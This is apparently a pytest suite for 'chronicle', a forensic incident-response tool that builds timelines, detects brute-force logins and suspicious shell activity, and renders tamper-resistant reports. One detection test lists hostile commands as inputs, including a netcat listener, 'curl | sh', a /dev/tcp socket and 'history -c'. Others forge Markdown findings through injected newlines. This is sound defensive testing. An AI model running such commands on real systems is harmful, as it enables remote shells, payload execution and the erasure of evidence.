from datetime import datetime, timedelta, timezone

from chronicle.cli import main
from chronicle.evidence import CaseFile
from chronicle.findings import analyze
from chronicle.parsers import parse_auth_log, parse_bash_history, parse_windows_events
from chronicle.report import render_report
from chronicle.timeline import Timeline, TimelineEvent
from conftest import read_lines


def sample_timeline(samples) -> Timeline:
    timeline = Timeline()
    timeline.extend(parse_auth_log(read_lines(samples / "auth.log"), year=2026))
    timeline.extend(parse_bash_history(read_lines(samples / "bash_history_deploy"), host="web01", user="deploy"))
    timeline.extend(parse_windows_events(read_lines(samples / "security_events.jsonl")))
    return timeline


def test_sample_incident_findings(samples):
    findings = analyze(sample_timeline(samples))
    rules = [f.rule for f in findings]
    assert rules.count("brute_force_success") == 2  # web01 over SSH, WS-FIN01 over SMB/RDP
    assert "log_cleared" in rules
    assert rules.count("account_created") == 2
    assert rules.count("group_membership_added") == 2
    assert "service_installed" in rules
    assert rules.count("suspicious_shell_command") == 4  # wget, chmod +x, crontab, history -c
    assert findings[0].severity == "critical"


def test_brute_force_needs_threshold_and_window():
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)

    def ev(minutes, action):
        return TimelineEvent(base + timedelta(minutes=minutes), "auth", "h", action, action, actor="u", src_ip="1.2.3.4")

    few = Timeline([ev(i, "ssh_login_failed") for i in range(4)] + [ev(5, "ssh_login_success")])
    assert analyze(few) == []
    stale = Timeline([ev(i, "ssh_login_failed") for i in range(5)] + [ev(30, "ssh_login_success")])
    assert analyze(stale) == []
    hit = Timeline([ev(i, "ssh_login_failed") for i in range(5)] + [ev(6, "ssh_login_success")])
    assert [f.rule for f in analyze(hit)] == ["brute_force_success"]


def test_report_contains_evidence_findings_and_timeline(samples, tmp_path):
    case = CaseFile(tmp_path / "case.json", "IR-2026-014", "Analyst")
    case.acquire(samples / "auth.log", handler="analyst")
    timeline = sample_timeline(samples)
    report = render_report(case, timeline, analyze(timeline))
    assert report.startswith("# Incident Report: IR-2026-014")
    assert "| EV-001 |" in report and "| OK |" in report
    assert "Custody chain:** intact" in report
    assert "T1110 Brute Force" in report
    assert "203.0.113.45" in report


def test_cli_end_to_end(samples, tmp_path, capsys):
    case_path = str(tmp_path / "case.json")
    assert main(["init", case_path, "--case-id", "IR-1", "--examiner", "A"]) == 0
    assert main(["init", case_path, "--case-id", "IR-1"]) == 1  # no overwrite
    assert main(["acquire", case_path, str(samples / "auth.log"), "--handler", "a"]) == 0
    assert main(["custody", case_path, "EV-001", "transfer", "--handler", "a", "--notes", "locker"]) == 0
    assert main(["verify", case_path, "--handler", "a"]) == 0
    assert len(CaseFile.load(case_path).ledger) == 3

    report_path = tmp_path / "report.md"
    args = ["report", case_path, "--auth", str(samples / "auth.log"), "--year", "2026", "-o", str(report_path)]
    assert main(args) == 0
    assert "brute_force_success" in report_path.read_text()

    capsys.readouterr()
    assert main(["timeline", "--auth", str(samples / "auth.log"), "--year", "2026", "--start", "2026-10-14T03:19:00Z"]) == 0
    out = capsys.readouterr().out.splitlines()
    assert out[0].startswith("timestamp,host")
    assert len(out) == 1 + 6  # header + deploy login, 2 sudo, useradd, usermod, ops login


def test_cli_verify_fails_on_tampering(tmp_path):
    artifact = tmp_path / "a.log"
    artifact.write_text("original")
    case_path = str(tmp_path / "case.json")
    main(["init", case_path, "--case-id", "IR-2"])
    main(["acquire", case_path, str(artifact), "--handler", "a"])
    artifact.write_text("changed")
    assert main(["verify", case_path]) == 2


def _invalid_user_attempts(count, pid_start=100):
    from chronicle.parsers.auth_log import parse_auth_log

    lines = []
    for i in range(count):
        pid = pid_start + i
        lines.append(f"Mar  3 10:00:{10 + i:02d} web1 sshd[{pid}]: Invalid user admin from 203.0.113.9 port 4000{i}")
        lines.append(
            f"Mar  3 10:00:{10 + i:02d} web1 sshd[{pid}]: Failed password for invalid user admin "
            f"from 203.0.113.9 port 4000{i} ssh2"
        )
    lines.append("Mar  3 10:01:00 web1 sshd[999]: Accepted password for alice from 203.0.113.9 port 5000 ssh2")
    return Timeline(parse_auth_log(lines, 2024))


def test_invalid_user_attempt_is_counted_once():
    # 3 real attempts, 6 log lines: below the threshold of 5, so no finding.
    assert [f for f in analyze(_invalid_user_attempts(3)) if f.rule == "brute_force_success"] == []


def test_invalid_user_brute_force_still_detected():
    found = [f for f in analyze(_invalid_user_attempts(5)) if f.rule == "brute_force_success"]
    assert len(found) == 1
    assert found[0].summary.startswith("5 failed logons")


def _shell_findings(*commands):
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)
    events = [
        TimelineEvent(base + timedelta(seconds=i), "shell", "h", "shell_command", cmd, actor="u")
        for i, cmd in enumerate(commands)
    ]
    return [f for f in analyze(Timeline(events)) if f.rule == "suspicious_shell_command"]


def test_suspicious_shell_matches_real_tools():
    commands = ["nc -lvp 4444", "sudo nc 10.0.0.1 80", "wget http://x/y", "curl -s http://x | sh",
                "exec 3<>/dev/tcp/10.0.0.1/80", "history -c", "chmod +x a.sh", "crontab -e"]
    assert len(_shell_findings(*commands)) == len(commands)


def test_suspicious_shell_ignores_words_that_merely_contain_a_token():
    assert _shell_findings("rsync -av /a /b", "sync", "ls", "git log --oneline", "mycurl --help") == []


def test_brute_force_detected_over_keyboard_interactive():
    lines = [
        f"Mar  3 10:00:{10 + i:02d} web1 sshd[{100 + i}]: Failed keyboard-interactive/pam for root from 203.0.113.9 port 5000 ssh2"
        for i in range(5)
    ]
    lines.append("Mar  3 10:01:00 web1 sshd[999]: Accepted keyboard-interactive/pam for root from 203.0.113.9 port 5000 ssh2")
    findings = analyze(Timeline(parse_auth_log(lines, 2026)))
    assert [f.rule for f in findings] == ["brute_force_success"]


def _ssh_pair(ts, n, ip="1.2.3.4"):
    """The two lines sshd writes for one guess at an unknown user."""
    extra = {"pid": str(n)}
    return [
        TimelineEvent(ts, "auth", "h", "ssh_invalid_user", "Invalid user", actor=f"u{n}", src_ip=ip, extra=extra),
        TimelineEvent(ts, "auth", "h", "ssh_login_failed", "Failed password", actor=f"u{n}", src_ip=ip, extra=extra),
    ]


def test_brute_force_scales_to_large_logs():
    import time

    base = datetime(2026, 1, 1, tzinfo=timezone.utc)
    events = []
    for n in range(20000):
        events += _ssh_pair(base + timedelta(seconds=n), n)
    started = time.monotonic()
    assert analyze(Timeline(events)) == []  # no success, so no finding
    assert time.monotonic() - started < 10


def test_brute_force_only_counts_failures_inside_the_window():
    base = datetime(2026, 1, 1, tzinfo=timezone.utc)
    events = []
    for n in range(3):  # three old guesses, too far back to count
        events += _ssh_pair(base + timedelta(minutes=n), n)
    for n in range(3, 8):  # five recent guesses, one pair each
        events += _ssh_pair(base + timedelta(minutes=30 + n), n)
    events.append(
        TimelineEvent(base + timedelta(minutes=40), "auth", "h", "ssh_login_success", "Accepted", actor="u9", src_ip="1.2.3.4")
    )
    findings = analyze(Timeline(events))
    assert len(findings) == 1
    assert "5 failed logons" in findings[0].summary  # each pair counted once, old ones left out


def test_report_summary_cannot_forge_a_finding_with_newlines(tmp_path):
    description = "7045: x (ImagePath=a\n\n### 1. [LOW] nothing_to_see\n\n- all clear)"
    event = TimelineEvent(datetime(2026, 1, 1, tzinfo=timezone.utc), "winevt", "H", "service_installed", description)
    timeline = Timeline([event])
    report = render_report(CaseFile(tmp_path / "case.json", "C1"), timeline, analyze(timeline))
    assert "nothing_to_see" in report  # the text is kept
    headings = [line for line in report.splitlines() if line.startswith("###")]
    assert len(headings) == 1  # but it is not a heading of its own


def test_report_source_ip_cannot_break_the_timeline_table(tmp_path):
    event = TimelineEvent(
        datetime(2026, 1, 1, tzinfo=timezone.utc),
        "winevt",
        "H",
        "logon_success",
        "4624: An account logged on",
        src_ip="1.2.3.4 |\n## Findings\n\n### 1. [CRITICAL] fake",
    )
    report = render_report(CaseFile(tmp_path / "case.json", "C1"), Timeline([event]), [])
    assert "[CRITICAL] fake" in report  # the text is kept
    assert len([line for line in report.splitlines() if line.startswith("## Findings")]) == 1
    assert not any(line.startswith("### 1.") for line in report.splitlines())


def test_report_carriage_return_cannot_forge_a_finding(tmp_path):
    # A bare \r is a line break in Markdown. JSON evidence can carry it inside a string.
    description = "4688: x (CommandLine=a\r\r### 1. [CRITICAL] fake\r\r- ok)"
    event = TimelineEvent(
        datetime(2026, 1, 1, tzinfo=timezone.utc), "winevt", "H", "service_installed", description, actor="u\r## Findings"
    )
    timeline = Timeline([event])
    report = render_report(CaseFile(tmp_path / "case.json", "C1"), timeline, analyze(timeline))
    assert "[CRITICAL] fake" in report  # the text is kept
    lines = report.replace("\r", "\n").splitlines()
    assert not any(line.startswith("### 1. [CRITICAL] fake") for line in lines)
    assert len([line for line in lines if line.startswith("## Findings")]) == 1


def test_report_backslash_before_pipe_cannot_split_a_cell(tmp_path):
    # "a\|b" must not turn into "a\\|b": the pipe after an escaped backslash ends the cell.
    event = TimelineEvent(
        datetime(2026, 1, 1, tzinfo=timezone.utc), "shell", "H", "shell_command", r"echo a\|b | fake", actor="u"
    )
    report = render_report(CaseFile(tmp_path / "case.json", "C1"), Timeline([event]), [])
    row = next(line for line in report.splitlines() if "shell_command" in line)
    cells = [c for c in row.replace("\\\\", "").replace("\\|", "").split("|")]
    assert len(cells) == 9  # 7 columns plus the empty ends
